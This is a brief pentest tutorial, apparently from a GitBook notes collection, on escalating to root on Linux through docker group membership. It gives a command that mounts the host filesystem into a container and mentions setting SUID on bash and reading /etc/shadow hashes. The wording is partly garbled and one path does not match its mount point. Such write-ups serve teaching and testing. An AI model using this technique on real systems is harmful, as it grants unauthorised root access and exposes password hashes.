---
icon: users
---

# User Group (Docker) - Linux Privilege Escalation

> In Docker, access to system resources is managed differently from a traditional operating system such as Linux. Docker uses concepts such as images, containers and volumes to encapsulate and execute applications in isolation.

With the low-privileged user **jordan**, we can **run Docker commands**:

<figure><img src="../../.gitbook/assets/Pasted image 20231127222341.png" alt=""><figcaption></figcaption></figure>

With the following command, we launch a Docker that ** stores root** user root:

```bash
docker run --rm -dit -v /:/mnt/root --name privesc ubuntu
```

We could also grant **suid permits** to Bash:

<figure><img src="../../.gitbook/assets/Pasted image 20231127223425.png" alt=""><figcaption></figcaption></figure>

When we go to the **/mnt/etc/shadow** file, we find the minced passwords:

<figure><img src="../../.gitbook/assets/Pasted image 20231127223154.png" alt=""><figcaption></figcaption></figure>
